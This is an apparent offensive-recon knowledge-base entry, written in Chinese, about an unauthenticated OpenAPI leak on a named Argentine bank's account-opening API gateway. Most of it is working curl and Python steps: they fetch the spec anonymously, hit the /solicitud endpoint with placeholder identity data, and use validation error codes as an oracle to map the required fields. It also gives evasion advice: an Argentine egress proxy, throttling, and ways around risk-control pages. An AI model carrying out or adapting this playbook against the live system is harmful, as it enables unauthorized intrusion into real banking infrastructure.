# hb3 /api/v2/ms-alta-en-linea/v3/api-docs 未授权 OpenAPI 泄露

## 0. 是什么 / 为什么算数

hb3 公网 API 网关把各微服务挂在自己的业务前缀下（`/api/v2/<ms-name>/...`），其中开户微服务 `ms-alta-en-linea` 的 springdoc 资源
`/api/v2/ms-alta-en-linea/v3/api-docs` **没有任何鉴权**，匿名即可拿到完整 OpenAPI 3.1.0 文档：

- `info.title = ms-alta-en-linea`，`info.version = 1.10.9`
- `paths` 18 条，逐条带 parameters / requestBody / responses schema
- 字段级的枚举与必填约束（`components.schemas`）

同一前缀下的业务端点（如 `POST /solicitud`）也**匿名可达参数校验层**，且校验先于 `data` 密文解密，
返回业务错误码而不是网关错误 —— 等于把"开户链必填字段"变成可离线穷举的 oracle。

```
GET /api/v2/ms-alta-en-linea/v3/api-docs HTTP/1.1
Host: hb3.redlink.com.ar
X-Fiid: 0903
X-Channel-Id: HB3DE
Accept: application/json

HTTP/1.1 200
content-type: application/json
44.8KB
{"openapi":"3.1.0","info":{"title":"ms-alta-en-linea","version":"1.10.9"},"paths":{ ... 18 ... }}
```

> 注：文档里给的 `data` 是加密串；本条目**不解密**，只用校验层错误码差分探测结构。

## 1. 前置条件

1. 能访问 `https://hb3.redlink.com.ar` 443。
2. 出口优先阿根廷 IP（本环境 `127.0.0.1:17890`，Python 用 `trust_env=False`）。非 AR 出口常见表现是代理页 / 风控页，
   判据会失效（见 §5）。
3. **无需任何凭证**。`X-Fiid` / `X-Channel-Id` 是租户与渠道选择头，不是认证。
4. 匿名 guest Bearer 只在 `/interno` 分支需要；实测带 Bearer 打 `/interno/encriptador/encrypt` 仍
   `403 fault filter abort`，不要以为拿到 token 就通了。

## 2. 复现：一击判定

```bash
HOST=hb3.redlink.com.ar
curl -sS -o openapi.json \
     -D r1.hdr \
     -w '%{http_code} %{size_download} %{content_type}\n' \
     -H 'X-Fiid: 0903' \
     -H 'X-Channel-Id: HB3DE' \
     -H 'Accept: application/json' \
     "https://$HOST/api/v2/ms-alta-en-linea/v3/api-docs"
```

命中判据（四条必须同时成立）：

1. `200`
2. `content-type: application/json`
3. body 首字符是 `{`
4. body 含 `"openapi":"3.1.0"` 且 `"info":{"title":"ms-alta-en-linea"`

正常样本规模：约 44.8KB、`paths` 18 条。

## 3. 解析

```bash
python3 - <<'EOF'
import json
d = json.load(open('openapi.json'))
print(d['openapi'], d['info'])
print('servers', d.get('servers'))
print('paths', len(d.get('paths', {})))
for p, m in d['paths'].items():
    for verb, op in m.items():
        rb = op.get('requestBody', {}).get('content', {})
        print(verb.upper(), p, '| body schemas:', list(rb), '| params:', [x.get('name') for x in op.get('parameters', [])])
print(json.dumps(d.get('components', {}).get('schemas', {}), indent=1, ensure_ascii=False)[:4000])
print('securitySchemes', d.get('components', {}).get('securitySchemes'))
EOF
```

把 `/solicitud` 一类写端点的 `requestBody` 字段名、类型、`enum`、`required` 抄下来，作为下一步的合法占位 body。

## 4. 验证业务端点真的匿名可达校验层

```bash
curl -sS -o b1.json -w '\n%{http_code}\n' \
     -H 'Content-Type: application/json' \
     -H 'X-Fiid: 0903' -H 'X-Channel-Id: HB3DE' \
     -d '{"data":"XXXX","documento":"13918550","genero":"M","tramite":null,"fotoFrente":null,"fotoDorso":null,"ejemplarDocumento":"A"}' \
     "https://hb3.redlink.com.ar/api/v2/ms-alta-en-linea/solicitud"
cat b1.json
```

实测：

```
HTTP/1.1 400
{"code":"ANL_LINEA_VAL_REQ_ERROR"}
```

判读：

- `400` + `ANL_LINEA_VAL_REQ_ERROR` = **已进微服务参数校验层**，业务码生效（`ANL_LINEA_VAL_*` 是 ms-alta-en-linea 的校验域）。
- 校验在 `data` 解密之前 → 加密串给假值也能测字段，不必先解 `data`。
- 逐字段补值/置空、按错误码差分，即可还原必填项、长度/格式约束与枚举取值。
- 只读探测用不重复的 `documento`，`/solicitud` 在完整且合法时才会真正建单；节流 ≥2s。

## 5. 失败排查

| 现象 | 原因 | 处理 |
|---|---|---|
| 404 | 前缀不完整（漏 `/v2` 或漏微服务名），或换成了根 `/v3/api-docs` | 用完整 `/api/v2/ms-alta-en-linea/v3/api-docs` |
| 200 但首字符 `<` | 代理页 / SPA 回落 / 风控页 | 确认走 AR 出口，核 `content-type`，必要时 `--noproxy '*'` |
| 400 但 code 不是 `ANL_*` | 缺 `X-Fiid` / `X-Channel-Id`，路由不到微服务 | 补齐两枚头 |
| 401 / 403 | 该分支被网关或安全框架拦（`/interno/*` 常见 `fault filter abort`） | 换非 `/interno` 分支；或按需先自注册 guest 取 Bearer（对 `/interno` 仍可能无效） |
| 主文档 200 但想枚举分组 | springdoc 分组导出 | 试 `/v3/api-docs/swagger-config`，再按 group 取子文档 |

## 6. 与库内近邻条目的区别

- kb `springdoc-v3-api-docs-unauth-openapi-map-kgtest3`：通用 springdoc 根路径暴露的通用打法（博彩 SaaS）。
  本条是**另一个产品**（银行开户微服务）+ **带业务前缀的路径**，且额外给出"业务端点匿名直达校验层"这条判据，
  定级更低（low），定位是开户链的接口索引，不是资金面地图。
- kb `hb3-unauth-cuil-oracle-enterprise-recaptcha`、`hb3-login-act014-act016-anon-alias-oracle` 等：hb3 的
  账户/CUIL 面 oracle；本条是 `ms-alta-en-linea` 开户（alta en línea）面，端点族与错误码族都不同（`ANL_*` vs `USR_ACT*`），互补。